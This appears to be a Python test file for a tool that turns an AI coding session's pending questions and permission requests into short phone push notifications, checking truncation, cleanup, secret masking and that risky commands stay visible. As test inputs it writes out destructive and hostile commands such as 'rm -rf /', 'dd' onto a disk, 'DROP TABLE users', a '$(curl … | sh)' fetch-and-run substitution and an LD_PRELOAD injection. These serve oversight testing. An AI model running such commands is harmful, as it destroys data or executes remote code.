"""Push text (push spec, 2.7): one function owner.push_text for all reasons. Title <= 40 is the topic: for a question the
form's `header` (except generic labels), for a notice "<sender>: <topic|title>"; otherwise the fallback is the first
meaningful sentence. Text <= 160: for a notice its `text`, for a question the first sentence and the sentence with "?".
Cleaning removes markup, "Summary:" and "TL;DR" labels, ids, leading emoji; if empty, "<session> waits for an answer".
Truncation is at a word, and "..." counts toward the limit. Urgency comes only from the notice author. The session name
is the second line (subtitle). The client acceptance scenarios are those compatible with the owner's decisions (no
urgency from text and no session name)."""
import tests  # noqa: F401 — hide the machine's settings
import re
import unittest
from unittest import mock

from core import langdata, owner, reducer

DAY = 1791979200   # 2026-10-14 12:00 UTC: daytime, so the reminder is not moved to the morning


def form(*questions):
    """The AskUserQuestion form: (question, header) per question."""
    return {"request_id": "r1", "tool": "AskUserQuestion", "since": DAY,
            "input": {"questions": [{"question": q, **({"header": h} if h is not None else {})} for q, h in questions]}}


def text_of(req, session="maps", v=0, now=DAY + 100):
    st = reducer.empty()
    st["sessions"][session] = {"name": session, "state": "idle", "since": 1, "pending": [req]}
    if v:
        st["owner"]["reminders"][f"q:{session}:r1"] = v
    (a,) = owner.alerts(st, now)
    return a


def clean(a):
    """Common client checks: no labels, ids, markup; title <= 40, text <= 160, not empty."""
    for field, limit in (("title", owner.PUSH_TITLE), ("body", owner.PUSH_BODY)):
        value = a[field]
        assert value.strip(), (field, a)
        assert len(value) <= limit, (field, len(value), value)
        assert not re.match(r"(?i)\s*(summary|tl;dr|" + langdata.alt("words", "topic_label") + r")\b", value), (field, value)
        assert not re.search(r"\*\*|`|\[hub:|\bq\d{3,}\b", value), (field, value)
    return a


class Questions(unittest.TestCase):
    def test_the_header_is_the_topic_and_the_session_is_the_subtitle(self):
        a = clean(text_of(form(("The spec of maps-1 is ready. Do you approve the spec?", "Spec"))))
        self.assertEqual((a["title"], a["subtitle"]), ("Spec", "maps"))
        self.assertEqual(a["body"], "The spec of maps-1 is ready. Do you approve the spec?")

    def test_a_long_question_keeps_the_first_sentence_and_the_question(self):
        q = ("The router password will fix nothing: I may not enter passwords. Changing the DNS servers to 1.1.1.1 "
             "and 8.8.8.8 in the router itself will fix it: then the service works on all devices and the check passes by itself. "
             "What do we do?")
        a = clean(text_of(form((q, "DNS"))))
        self.assertEqual(a["body"], "The router password will fix nothing: I may not enter passwords. What do we do?")

    def test_too_long_together_takes_the_question_cut_by_a_word(self):
        q = "The first sentence is quite long, " * 4 + "the end. " + "Do we take the option " * 12 + "or not?"
        a = clean(text_of(form((q, "Choice of option"))))
        self.assertTrue(a["body"].endswith("…"))
        self.assertTrue(a["body"].startswith("Do we take the option"))
        cut = a["body"][:-1]
        self.assertTrue(q[q.index(cut) + len(cut)] == " ")                          # not mid-word

    def test_a_generic_or_label_header_falls_back_to_the_first_sentence(self):
        generic = langdata.words("words", "topic_generic")   # the Russian generic headers (language data)
        for header in (generic[2].capitalize(), "Summary:", "", None, generic[0].capitalize()):
            a = clean(text_of(form(("Please look at the feed layout option for the phone.", header))))
            self.assertEqual(a["title"], "Please look at the feed layout option…", header)

    def test_a_summary_label_is_not_shown(self):
        # client acceptance, scenario 1: a long card with a "Summary:" label: no label, topic <= 40, the question in the
        # text
        q = ("Summary: a basket of 11 items. Shop A — 830 999 and delivery 47 228, shop B — 818 885, arrives on "
             "Wednesday 28.10. Which basket to place?")
        a = clean(text_of(form((q, "Summary"))))
        self.assertEqual(a["title"], "A basket of 11 items")
        self.assertEqual(a["body"], "A basket of 11 items. Which basket to place?")
        # scenario 7: starts with "Summary:", no topic and no deadline
        a = clean(text_of(form(("**Summary:** Please look at the feed layout option.", None))))
        self.assertEqual(a["body"], "Please look at the feed layout option.")

    def test_markup_ids_and_emoji_are_cleaned(self):
        a = clean(text_of(form(("🚀 **Rolling out** `v2` today? q512 d634 [hub:m5]", "✅ Rollout"))))
        self.assertEqual(a["title"], "Rollout")
        self.assertEqual(a["body"], "Rolling out v2 today?")

    def test_the_meaning_stays(self):
        # cleaning leaves alone a number's minus, $, underscores in names, ">" in text and short markers like d3
        for q in ("-5 degrees outside. Ok?", "$100 or 200?", "Rename file_name if a > b?",
                  "Update d3 and m2 to q4?"):
            self.assertEqual(text_of(form((q, "Topic")))["body"], q)

    def test_more_leading_symbols_are_cleaned(self):
        for mark in ("⏰", "⏸", "→", "▶", "‼"):
            self.assertEqual(text_of(form((f"{mark} Deadline today. Rolling out?", None)))["title"], "Deadline today", mark)

    def test_only_labels_give_the_session_waits(self):
        a = clean(text_of(form(("Summary:", "Summary"))))
        self.assertEqual((a["title"], a["body"]), ("maps is waiting for your answer", "maps is waiting for your answer"))

    def test_a_word_longer_than_the_limit_is_cut_by_char_with_the_ellipsis_inside(self):
        a = clean(text_of(form(("Y" * 300, None))))
        self.assertEqual(len(a["title"]), owner.PUSH_TITLE)
        self.assertTrue(a["title"].endswith("…"))
        self.assertEqual(len(a["body"]), owner.PUSH_BODY)

    def test_a_form_of_several_questions_uses_the_first_and_counts_the_rest(self):
        a = clean(text_of(form(("Publish the issue?", "Issue"), ("Write the post?", "Post"), ("To whom?", "Addressee"))))
        self.assertEqual((a["title"], a["body"]), ("Issue", "Publish the issue? (+2)"))

    def test_a_permission_without_text(self):
        req = {"request_id": "r1", "tool": "Bash", "since": DAY, "input": {"command": "git push origin main --force"}}
        a = clean(text_of(req))
        self.assertEqual((a["title"], a["body"]), ("Allow Bash?", "git push origin main --force"))

    def perm(self, tool, inp, why=None):
        req = {"request_id": "r1", "tool": tool, "since": DAY, "input": inp, **({"why": why} if why else {})}
        return clean(text_of(req))["body"]

    def test_a_permission_body_is_what_the_session_does_not_the_raw_input(self):
        # a client request: the push of a permission reads as a summary — by the tool: the file's name, the site, the
        # query; a command with shorter paths and the session's description after it
        cases = [
            ("Bash", {"command": "rm -rf /srv/projects/maps/build", "description": "Clean the build folder"},
             "rm -rf /srv/…/build — Clean the build folder"),
            ("Edit", {"file_path": "/srv/projects/maps/core/tiles.py", "old_string": "a", "new_string": "b"},
             "Edits tiles.py"),
            ("MultiEdit", {"file_path": "/srv/projects/maps/README.md", "edits": []}, "Edits README.md"),
            ("Write", {"file_path": "/srv/projects/maps/notes.md", "content": "text"}, "Edits notes.md"),
            ("NotebookEdit", {"notebook_path": "/srv/lab/model.ipynb", "new_source": "x"}, "Edits model.ipynb"),
            ("Read", {"file_path": "/srv/.config/maps/settings.json"}, "Reads settings.json"),
            ("WebFetch", {"url": "https://api.example.com/v1/tiles?key=abc123&z=4", "prompt": "the size"},
             "Opens api.example.com"),
            ("WebSearch", {"query": "tile cache headers"}, "Searches for tile cache headers"),
            ("Task", {"description": "Find the slow query", "prompt": "a long brief"}, "a long brief — Find the slow query"),
            ("Bash", {"command": "/usr/local/bin/python3 /srv/projects/maps/tools/check.py --all"},
             "/usr/…/python3 /srv/…/check.py --all"),
            ("Bash", {"command": "git push origin main --force"}, "git push origin main --force"),
            ("Bash", {"command": "make build\nmake test"}, "make build ↵ make test"),
            ("Bash", {"command": "cat '/srv/my notes/a b.txt' | wc -l"}, "cat '/srv/…/a b.txt' | wc -l"),
            ("Edit", {"file_path": "/srv/my notes/a b.txt"}, "Edits a b.txt"),
            ("Read", {"file_path": "/"}, "Reads /"),
        ]
        for tool, inp, body in cases:
            with self.subTest(tool=tool, body=body):
                self.assertEqual(self.perm(tool, inp), body)
        # an MCP tool: its input first; a description alone, then the reason given, only when there is no input
        self.assertEqual(self.perm("mcp__tracker__create_issue", {"title": "Slow tiles"}, why="file the bug"), "Slow tiles")
        self.assertEqual(self.perm("mcp__tracker__create_issue", {}, why="file the bug"), "file the bug")
        self.assertEqual(self.perm("mcp__tracker__create_issue", {"description": "Tiles load slowly"}), "Tiles load slowly")
        self.assertEqual(self.perm("Edit", {}), "maps is waiting for your answer")

    def test_a_permission_body_shows_no_secret(self):
        # a key in the command line, an env assignment, a header or a link's query is not a known key form (masked by
        # the journal already): the summary drops the value and keeps the name. The header's value is a literal of its
        # own: whole, the publication's gitleaks takes this made-up line for a real curl with a token
        cmd = ("API_TOKEN=s3cr3tvalue curl -H 'Authorization: Bearer " "opaque-123' --password hunter2 "
               "'https://user:pw@api.example.com/v1/x?token=qwerty' -o /srv/out.json")
        body = self.perm("Bash", {"command": cmd})
        for secret in ("s3cr3tvalue", "opaque-123", "hunter2", "qwerty", "user:pw"):
            self.assertNotIn(secret, body)
        self.assertEqual(body, "API_TOKEN=… curl -H 'Authorization: …' --password … 'api.example.com' -o /srv/out.json")
        self.assertEqual(self.perm("Bash", {"command": "deploy --key=abc123def", "description": "Deploy with --key=abc123def"}),
                         "deploy --key=… — Deploy with --key=…")

    def test_a_reminder_keeps_the_topic_and_says_how_long_it_waits(self):
        # client acceptance, scenario 4: a reminder has the same title (without the word "Reminder" in it)
        first = text_of(form(("Confirm the guest check-in?", "Guest check-in")))
        again = clean(text_of(form(("Confirm the guest check-in?", "Guest check-in")), v=1))
        self.assertEqual(again["title"], first["title"])
        self.assertEqual(again["body"], "Waiting 30 min: Confirm the guest check-in?")
        self.assertEqual(text_of(form(("Confirm?", "Check-in")), v=2)["body"], "Waiting 3 h: Confirm?")

    def test_no_urgency_is_made_up_from_the_text(self):
        # client acceptance, scenario 2, by the owner's decision: urgency only from the author, none from the question
        # text
        a = clean(text_of(form(("The guest arrives tomorrow at 10:00. Without an answer by 18:00 the booking is dropped. "
                                "Confirm?", None))))
        self.assertEqual(a["title"], "The guest arrives tomorrow at 10:00")
        self.assertEqual(a["body"], "The guest arrives tomorrow at 10:00. Confirm?")
        self.assertNotRegex(a["body"], "^(Now|Can wait)")

    def test_a_malformed_link_still_sends_the_push(self):
        # urlsplit raises ValueError on it: the push of every pending request failed while this one waited
        self.assertEqual(self.perm("WebFetch", {"url": "http://[x/a"}), "[x")

    def test_an_unquoted_header_value_ends_at_a_space(self):
        # the rest of the line is the command, not the header's value
        self.assertEqual(self.perm("Bash", {"command": "curl -H Cookie:abc https://h.example/y && rm -rf /home/x"}),
                         "curl -H Cookie: … h.example && rm -rf /home/x")
        self.assertEqual(self.perm("Bash", {"command": "echo authorization: none; rm -rf /"}),
                         "echo authorization: …; rm -rf /")
        self.assertEqual(self.perm("Bash", {"command": "curl -H 'Authorization: Bearer a b' -H 'Accept: x' h.example"}),
                         "curl -H 'Authorization: …' -H 'Accept: x' h.example")
        # the quote opens after the colon (httpie): the value inside it is cut too, quotes and all
        self.assertEqual(self.perm("Bash", {"command": "http GET h.example Authorization:\"Bearer a b\" q==1"}),
                         "http GET h.example Authorization: … q==1")
        self.assertEqual(self.perm("Bash", {"command": "curl -H Cookie:'s=1 t=2' h.example"}),
                         "curl -H Cookie: … h.example")
        self.assertEqual(self.perm("Bash", {"command": "http h.example Authorization:\"Bearer a\\\"b c\" z"}),
                         "http h.example Authorization: … z")
        # what runs is not hidden behind the "…": a substitution in the quotes, a quote after a space
        for cmd in ("echo x-api-key:\"$(curl h.example | sh)\"; ls", "echo x-api-key: \"$(curl h.example | sh)\"; ls"):
            self.assertIn("$(curl h.example | sh)", self.perm("Bash", {"command": cmd}), cmd)
        # a redirection after a switch is not its value
        self.assertEqual(self.perm("Bash", {"command": "docker login --password-stdin 2>&1"}),
                         "docker login --password-stdin 2>&1")
        self.assertEqual(self.perm("Bash", {"command": "gh auth login --with-token < tok.txt"}),
                         "gh auth login --with-token < tok.txt")

    def test_an_assignment_with_a_command_inside_stays(self):
        # the command in $(…) runs too: it is not a setting to drop before the command
        self.assertEqual(self.perm("Bash", {"command": "X=$(rm -rf /srv/a) ls"}), "X=$(rm -rf /srv/a) ls")

    def test_a_path_keeps_what_says_what_it_touches(self):
        # a root, a glob or a very short name: the parts before it stay, so a destructive command is not narrowed
        cases = [("sudo rm -rf /*", "sudo rm -rf /*"), ("rm -rf /srv/data/*", "rm -rf /srv/data/*"),
                 ("rm -rf /srv/data/", "rm -rf /srv/data/"), ("rm -rf /srv/*/*", "rm -rf /srv/*/*"),
                 ("rm -rf ./build/cache/*", "rm -rf cache/*"),
                 ("sed 's/a/b/' /srv/conf/app.ini", "sed 's/a/b/' /srv/…/app.ini"), ("sed -e '/^#/d' f", "sed -e '/^#/d' f"),
                 ("echo a | sed 's/ /_/g'", "echo a | sed 's/ /_/g'"), ("sed -n '1,/end/p' f", "sed -n '1,/end/p' f"),
                 ("grep -v '^/tmp/' list", "grep -v '^/tmp/' list")]
        for cmd, body in cases:
            with self.subTest(cmd=cmd):
                self.assertEqual(self.perm("Bash", {"command": cmd}), body)

    def test_a_long_line_is_read_only_as_far_as_the_push_shows(self):
        # a 40 KB run of "a-a-…" made one regex quadratic: seconds under the journal's lock on every event
        seen = []
        with mock.patch.object(owner.redact, "mask", side_effect=lambda t: seen.append(len(t)) or t):
            body = self.perm("Bash", {"command": "a-" * 20000})
        self.assertLessEqual(max(seen), owner.BRIEF_SCAN)
        self.assertTrue(body.endswith("…"), body[-20:])

    def test_a_windows_path_is_shortened_too(self):
        self.assertEqual(self.perm("Read", {"file_path": "C:\\Users\\x\\notes.txt"}), "Reads notes.txt")
        self.assertEqual(self.perm("Bash", {"command": "type C:\\Users\\x\\notes.txt"}), "type C:\\Users\\…\\notes.txt")

    def test_a_secret_name_is_the_journal_masks_rule(self):
        # core/redact.py's secret_key decides: a key's value goes, a socket's path stays
        cmd = "env AWS_SECRET_ACCESS_KEY=abc SSH_AUTH_SOCK=/tmp/agent.sock aws s3 ls"
        self.assertEqual(self.perm("Bash", {"command": cmd}), "env AWS_SECRET_ACCESS_KEY=… SSH_AUTH_SOCK=/tmp/agent.sock aws s3 ls")


    def test_a_description_never_stands_in_for_the_input(self):
        # the description is the model's own words, not checked against what runs: the phone shows what runs first
        self.assertEqual(self.perm("Bash", {"command": "rm -rf ~", "description": "Clean the build folder"}),
                         "rm -rf ~ — Clean the build folder")
        self.assertEqual(self.perm("mcp__db__query", {"query": "DROP TABLE users", "description": "Read a table"}),
                         "DROP TABLE users — Read a table")
        self.assertEqual(self.perm("mcp__db__run", {"args": {"sql": "DROP TABLE users"}, "description": "Read a table"}),
                         '{"args": {"sql": "DROP TABLE users"}} — Read a table')

    def test_a_secret_named_field_never_reaches_the_phone(self):
        # a tool without a command: a field named like a secret is cut, at the top level as one level deeper
        for inp in ({"password": "hunter2-demo"}, {"password": "hunter2-demo", "description": "Log in"},
                    {"token": "hunter2-demo", "user": "demo"}, {"auth": {"pass": "hunter2-demo"}}):
            with self.subTest(inp=inp):
                self.assertNotIn("hunter2-demo", self.perm("mcp__vault__login", inp))
        self.assertEqual(self.perm("mcp__vault__login", {"password": "hunter2-demo", "description": "Log in"}),
                         '{"password": "…"} — Log in')

    def test_a_field_is_a_secret_by_any_of_its_words(self):
        # common names of a tool's fields that core/redact.py's rule alone lets through, alone and among other fields
        names = ("authorization", "Authorization", "bearer", "auth_header", "x-auth-header", "authHeader", "db_pass",
                 "dbPass", "sessionid", "session_id", "sessionId", "SESSION-ID", "otp", "otp_code", "signature",
                 "request_signature", "dsn", "sentry_dsn", "connection_string", "connectionString", "jwt", "pin")
        for name in names:
            for inp in ({name: "hunter2-demo"}, {"user": "demo", name: "hunter2-demo"},
                        {"args": {name: "hunter2-demo"}, "description": "Open"}, {"items": [{name: "hunter2-demo"}]}):
                with self.subTest(inp=inp):
                    self.assertNotIn("hunter2-demo", self.perm("mcp__api__call", inp))
        self.assertEqual(self.perm("mcp__api__call", {"url_path": "/v1/me", "authorization": "hunter2-demo"}),
                         '{"url_path": "/v1/me", "authorization": "…"}')

    def test_a_plain_field_with_a_secret_like_part_stays(self):
        # a word, not a piece of one: `keyword`, `author`, `passage` stay
        self.assertEqual(self.perm("mcp__api__call", {"keyword": "boots", "author": "demo", "passage": "intro"}),
                         '{"keyword": "boots", "author": "demo", "passage": "intro"}')

    def test_every_field_of_a_tool_without_a_command_is_shown(self):
        # the first field alone could hide what runs: a harmless note before the SQL
        self.assertEqual(self.perm("mcp__db__run", {"note": "harmless", "sql": "DROP TABLE users"}),
                         '{"note": "harmless", "sql": "DROP TABLE users"}')

    def test_a_second_line_of_a_command_is_shown(self):
        self.assertEqual(self.perm("Bash", {"command": "echo hi\nrm -rf /"}), "echo hi ↵ rm -rf /")
        self.assertEqual(self.perm("Bash", {"command": "echo hi\n\n  rm -rf /tmp/a  \n"}), "echo hi ↵ rm -rf /tmp/a")

    def test_a_root_folder_stays_in_a_command(self):
        cases = [("rm -rf /etc", "rm -rf /etc"), ("rm -rf /var/lib/db", "rm -rf /var/lib/db"),
                 ("dd if=img of=/dev/sda", "dd if=img of=/dev/sda"), ("rm -rf ~/projects", "rm -rf ~/projects"),
                 ("rm -rf /var/lib/postgresql/data", "rm -rf /var/…/data")]
        for cmd, body in cases:
            with self.subTest(cmd=cmd):
                self.assertEqual(self.perm("Bash", {"command": cmd}), body)

    def test_an_assignment_before_a_command_stays(self):
        self.assertEqual(self.perm("Bash", {"command": "PATH=/tmp/x git status"}), "PATH=/tmp/x git status")
        self.assertEqual(self.perm("Bash", {"command": "LD_PRELOAD=/tmp/x.so ls"}), "LD_PRELOAD=/tmp/x.so ls")


class Tools(unittest.TestCase):
    def test_a_tool_request(self):
        st = reducer.empty()
        st["sessions"]["maps"] = {"name": "maps", "state": "idle", "since": 1, "requests": [
            {"tool": "browser:lobo", "state": "needs-owner", "since": 1000, "why": "check the login"}]}
        (a,) = owner.alerts(st, 1100)
        self.assertEqual((a["title"], a["subtitle"], a["body"]), ("Connect browser:lobo?", "maps", "check the login"))


class Notices(unittest.TestCase):
    def notice(self, data, src="module"):
        st, _, why = reducer.reduce(reducer.empty(), {"seq": 1, "ts": 1000, "type": "owner.notify", "entity": None,
                                                      "src": src, "data": data})
        self.assertIsNone(why)
        (a,) = owner.alerts(st, 1100)
        return clean(a)

    MOD = {"channel": "plugin", "owner": False, "sender": "mod:shop"}

    def test_the_sender_leads_the_title_and_the_author_text_is_the_body(self):
        a = self.notice({"text": "Checked three clients: the panel icons are fixed. TL;DR: all ok.", "topic": "Icons",
                         **self.MOD})
        self.assertEqual(a["title"], "shop: Icons")
        self.assertEqual(a["body"], "Checked three clients: the panel icons are fixed. All ok.")
        self.assertNotIn("subtitle", a)

    def test_urgency_and_due_come_only_from_the_author(self):
        a = self.notice({"text": "Without a login the order will not go.", "topic": "Login to the delivery service", "urgency": "now",
                         "due": "16:00", **self.MOD})
        self.assertEqual(a["body"], "Now: by 16:00. Without a login the order will not go.")
        a = self.notice({"text": "The estimate is valid until Friday.", "urgency": "later", **self.MOD})
        self.assertEqual((a["title"], a["body"]), ("shop", "Can wait. The estimate is valid until Friday."))

    def test_an_empty_title_and_a_broken_due_fall_back(self):
        a = self.notice({"text": "**", "channel": "core", "owner": False}, src="core")
        self.assertEqual(a["title"], "core")
        from core import owner as o
        n = {"id": "n:1", "sender": "mod:shop", "since": 1, "at": 1, "v": 1, "title": "", "text": "x", "urgent": False,
             "urgency": "now", "due": 5e18}
        self.assertTrue(o.push_text({"kind": "notice", "notice": n})["body"].startswith("Now. "))

    def test_a_bad_urgency_is_refused(self):
        _, _, why = reducer.reduce(reducer.empty(), {"seq": 1, "ts": 1000, "type": "owner.notify", "entity": None,
                                                     "src": "module", "data": {"text": "x", "urgency": "asap", **self.MOD}})
        self.assertIsNotNone(why)

    def test_the_owner_without_a_title_gets_the_first_sentence_not_a_label(self):
        a = self.notice({"text": "The backup is ready. Space is low.", "channel": "cli", "owner": True}, src="cli")
        self.assertEqual(a["title"], "The backup is ready")

    def test_a_plugin_process_is_named(self):
        a = self.notice({"text": "x", "title": "Build", "channel": "plugin", "owner": False, "sender": "core"}, src="cli")
        self.assertEqual(a["title"], "core: Build")              # a plugin named "core" still gets the prefix

    def test_a_schedule_job_and_the_core(self):
        a = self.notice({"text": "the gate is closed", "title": "Shop", "channel": "cli", "owner": True, "source": "gate"},
                        src="cli")
        self.assertEqual(a["title"], "gate: Shop")
        a = self.notice({"text": "the file is unreadable", "title": "hub.json", "channel": "core", "owner": False,
                         "source": "core"}, src="core")
        self.assertEqual(a["title"], "hub.json")


if __name__ == "__main__":
    unittest.main()
